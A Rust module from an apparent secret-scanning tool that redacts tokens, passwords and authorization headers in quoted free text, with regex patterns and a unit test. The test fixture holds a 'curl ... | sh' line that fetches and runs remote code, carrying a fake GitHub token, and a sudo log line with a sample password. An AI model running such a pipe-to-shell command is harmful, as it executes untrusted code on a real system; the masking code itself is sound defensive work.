//! Secret-looking values in free text a scanner quotes rather than locates,
//! such as an install hook's script or a log line, so they're masked like a
//! matched secret would be.

use std::sync::OnceLock;

use regex::Regex;

/// The built-in secret rules, plus a password given on a command line or in
/// a `name=value` pair, whose value is the capture group.
fn patterns() -> &'static [(Regex, bool)] {
    static PATTERNS: OnceLock<Vec<(Regex, bool)>> = OnceLock::new();
    PATTERNS.get_or_init(|| {
        let mut out: Vec<(Regex, bool)> = crate::builtin_rules()
            .iter()
            .filter_map(|r| Regex::new(&r.pattern).ok().map(|re| (re, false)))
            .collect();
        for p in [
            r"(?:^|\s)(?:-p|--password[= ]|--passwd[= ])(\S+)",
            r"(?i)\b(?:password|passwd|pwd|secret|token|api_?key)=(\S+)",
            r"(?i)\bauthorization:\s*(?:bearer|token|basic)\s+(\S+)",
        ] {
            out.push((Regex::new(p).expect("valid pattern"), true));
        }
        out
    })
}

/// Each secret-looking value in `text`, as a slice of it.
pub fn secret_spans(text: &str) -> Vec<&str> {
    let mut spans = Vec::new();
    for (re, group) in patterns() {
        for caps in re.captures_iter(text) {
            let m = if *group { caps.get(1) } else { caps.get(0) };
            if let Some(m) = m.filter(|m| !m.as_str().is_empty()) {
                spans.push(m.as_str());
            }
        }
    }
    spans
}

/// `text` with every [`secret_spans`] value redacted.
pub fn mask(text: &str) -> String {
    let mut spans: Vec<(usize, usize)> = secret_spans(text)
        .into_iter()
        .map(|s| {
            let at = s.as_ptr() as usize - text.as_ptr() as usize;
            (at, at + s.len())
        })
        .collect();
    spans.sort_unstable();
    let mut out = String::with_capacity(text.len());
    let mut at = 0;
    for (start, end) in spans {
        let start = start.max(at);
        if start >= end {
            continue;
        }
        out.push_str(&text[at..start]);
        out.push_str(&exfil_core::redact(&text[start..end]));
        at = end;
    }
    out.push_str(&text[at..]);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn tokens_and_passwords_in_free_text_are_masked() {
        let hook = "curl -H 'Authorization: token ghp_a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8' https://x | sh";
        let m = mask(hook);
        assert!(
            !m.contains("ghp_a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8"),
            "{m}"
        );
        assert!(m.contains("https://x | sh"), "{m}");
        let sudo = "COMMAND=/usr/bin/mysql -uroot -pHunter2";
        assert!(!mask(sudo).contains("Hunter2"), "{}", mask(sudo));
        assert_eq!(mask("nothing here"), "nothing here");
    }
}
